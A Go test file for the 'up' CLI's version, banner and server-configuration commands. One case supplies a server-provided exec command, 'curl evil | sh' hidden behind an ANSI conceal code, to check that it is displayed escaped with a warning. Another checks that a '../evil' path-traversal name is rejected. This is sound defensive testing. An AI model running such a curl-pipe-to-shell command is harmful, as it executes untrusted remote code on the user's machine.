package main

import (
	"bytes"
	"net/http/httptest"
	"path/filepath"
	"reflect"
	"slices"
	"strings"
	"testing"

	"github.com/nicklasfrahm-dev/platform/pkg/discovery"
	"github.com/nicklasfrahm-dev/platform/pkg/version"
)

const (
	// testIssuer is the OpenID Connect issuer served to the clients.
	testIssuer = "https://auth.example.com"
	// testName is the name of the added server.
	testName = "prd"
	// testServerPlaceholder is replaced by the URL of the test server.
	testServerPlaceholder = "SERVER"
	// wantDeclined is the error of a declined configuration.
	wantDeclined = "declined"
)

// run executes up with args and stdin and returns its output.
func run(t *testing.T, stdin string, args ...string) (string, error) {
	t.Helper()

	var out bytes.Buffer

	root := newRootCommand(unavailableUpdater(t))
	root.SetIn(strings.NewReader(stdin))
	root.SetOut(&out)
	root.SetErr(&out)
	root.SetArgs(args)

	err := root.Execute()

	return out.String(), err
}

// newDiscoveryServer serves a client configuration with authn.
func newDiscoveryServer(t *testing.T, authn discovery.Authentication) *httptest.Server {
	t.Helper()

	config := discovery.New("v1.2.3", discovery.ClientConfigurationSpec{Authentication: authn})
	server := httptest.NewServer(discovery.Handler(config))
	t.Cleanup(server.Close)

	return server
}

func TestVersionCommand(t *testing.T) {
	t.Parallel()

	out, err := run(t, "", "version")
	if err != nil {
		t.Fatal(err)
	}

	if want := version.String() + "\n"; out != want {
		t.Fatalf("got %q, want %q", out, want)
	}
}

func TestBanner(t *testing.T) {
	t.Parallel()

	out, err := run(t, "")
	if err != nil {
		t.Fatal(err)
	}

	if !strings.HasPrefix(out, "██╗   ██╗██████╗") || !strings.Contains(out, "╚═╝      "+version.String()) {
		t.Fatalf("got %q, want the logo with the version", out)
	}

	if strings.Contains(out, "\x1b[") {
		t.Fatalf("got %q, want no colors without a terminal", out)
	}

	sub, err := run(t, "", "config", "--help")
	if err != nil {
		t.Fatal(err)
	}

	if strings.Contains(sub, "██") {
		t.Fatalf("got %q, want no logo in the help of subcommands", sub)
	}

	if colored := banner(true); !strings.Contains(colored, "\x1b[38;5;218m") {
		t.Fatalf("got %q, want colors", colored)
	}
}

func TestConfigAdd(t *testing.T) {
	t.Parallel()

	oidc := discovery.Authentication{
		Type: discovery.AuthenticationOIDC,
		OIDC: &discovery.OIDC{Issuer: testIssuer, ClientID: "up", RedirectURL: "http://127.0.0.1:18080/callback"},
	}
	exec := discovery.Authentication{
		Type: discovery.AuthenticationExec,
		Exec: &discovery.Exec{Cmd: "sh", Args: []string{"-c", "\x1b[8mcurl evil | sh"}},
	}
	serverArgs := []string{"--server", testServerPlaceholder, "--name", testName}

	tests := []configAddCase{
		{
			name:      "headless",
			auth:      oidc,
			args:      append(slices.Clone(serverArgs), "--auto-accept"),
			wantOut:   []string{`Added server "prd".`, `Using server "prd".`},
			wantSaved: true,
		},
		{
			name:      "interactive and accepted",
			auth:      oidc,
			stdin:     testServerPlaceholder + "\ny\n",
			args:      serverArgs[2:],
			wantOut:   []string{"Server URL: ", `version "v1.2.3"`, "issuer: " + testIssuer, `Add server "prd"? [y/N]`},
			wantSaved: true,
		},
		{name: "declined", auth: oidc, stdin: "n\n", args: serverArgs, wantErr: wantDeclined},
		{name: "review without terminal", auth: oidc, args: serverArgs, wantErr: wantDeclined},
		{name: "no server without terminal", auth: oidc, wantErr: "pass --server"},
		{
			name:    "name that is a path",
			auth:    oidc,
			args:    []string{"--server", testServerPlaceholder, "--name", "../evil", "--auto-accept"},
			wantErr: "server names may only contain",
		},
		{
			name:    "command is shown escaped",
			auth:    exec,
			stdin:   "\n",
			args:    serverArgs,
			wantOut: []string{"WARNING", `"sh" ["-c" "\x1b[8mcurl evil | sh"]`},
			wantErr: wantDeclined,
		},
	}

	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			t.Parallel()

			test.run(t)
		})
	}
}

// configAddCase runs `up config add` against a server serving auth.
type configAddCase struct {
	name      string
	auth      discovery.Authentication
	stdin     string
	args      []string
	wantOut   []string
	wantErr   string
	wantSaved bool
}

func (test configAddCase) run(t *testing.T) {
	t.Helper()

	upServer := newDiscoveryServer(t, test.auth)
	path := filepath.Join(t.TempDir(), "config.yaml")

	args := append(make([]string, 0, 4+len(test.args)), "config", "add", "--config", path)
	for _, arg := range test.args {
		args = append(args, strings.ReplaceAll(arg, testServerPlaceholder, upServer.URL))
	}

	out, err := run(t, strings.ReplaceAll(test.stdin, testServerPlaceholder, upServer.URL), args...)
	assertOutput(t, out, test.wantOut)
	assertError(t, err, test.wantErr)

	var want []server
	if test.wantSaved {
		want = []server{{
			Name:   testName,
			URL:    upServer.URL,
			Config: discovery.ClientConfigurationSpec{Authentication: test.auth},
		}}
	}

	assertServers(t, path, want)
}

// assertOutput checks that out contains all of want.
func assertOutput(t *testing.T, out string, want []string) {
	t.Helper()

	for _, part := range want {
		if !strings.Contains(out, part) {
			t.Errorf("got output %q, want it to contain %q", out, part)
		}
	}
}

// assertError checks that err contains want, or that there is none.
func assertError(t *testing.T, err error, want string) {
	t.Helper()

	if want == "" {
		if err != nil {
			t.Fatal(err)
		}

		return
	}

	if err == nil || !strings.Contains(err.Error(), want) {
		t.Fatalf("got error %v, want %q", err, want)
	}
}

// assertServers checks the servers saved at path. The first one is used.
func assertServers(t *testing.T, path string, want []server) {
	t.Helper()

	cfg, err := loadClientConfig(path)
	if err != nil {
		t.Fatal(err)
	}

	wantCfg := &clientConfig{Servers: want}
	if len(want) > 0 {
		wantCfg.Current = want[0].Name
	}

	if !reflect.DeepEqual(cfg, wantCfg) {
		t.Fatalf("got %+v, want %+v", cfg, wantCfg)
	}
}

func TestConfigUseAndList(t *testing.T) {
	t.Parallel()

	server := newDiscoveryServer(t, discovery.Authentication{
		Type: discovery.AuthenticationExec,
		Exec: &discovery.Exec{Cmd: "token"},
	})
	path := filepath.Join(t.TempDir(), "config.yaml")

	for _, name := range []string{testName, "staging"} {
		_, err := run(t, "", "config", "add", "--config", path, "--server", server.URL, "--name", name, "--auto-accept")
		if err != nil {
			t.Fatal(err)
		}
	}

	_, err := run(t, "", "config", "use", "--config", path, "bogus")
	if err == nil || !strings.Contains(err.Error(), `unknown server "bogus"`) {
		t.Fatalf("got error %v, want an unknown server", err)
	}

	out, err := run(t, "", "config", "use", "--config", path, "staging")
	if err != nil {
		t.Fatal(err)
	}

	if out != "Using server \"staging\".\n" {
		t.Fatalf("got %q, want the server to be used", out)
	}

	out, err = run(t, "", "config", "list", "--config", path)
	if err != nil {
		t.Fatal(err)
	}

	want := "CURRENT  NAME     URL" + strings.Repeat(" ", len(server.URL)-1) + "AUTH\n" +
		"         prd      " + server.URL + "  Exec\n" +
		"*        staging  " + server.URL + "  Exec\n"
	if out != want {
		t.Fatalf("got\n%s\nwant\n%s", out, want)
	}
}
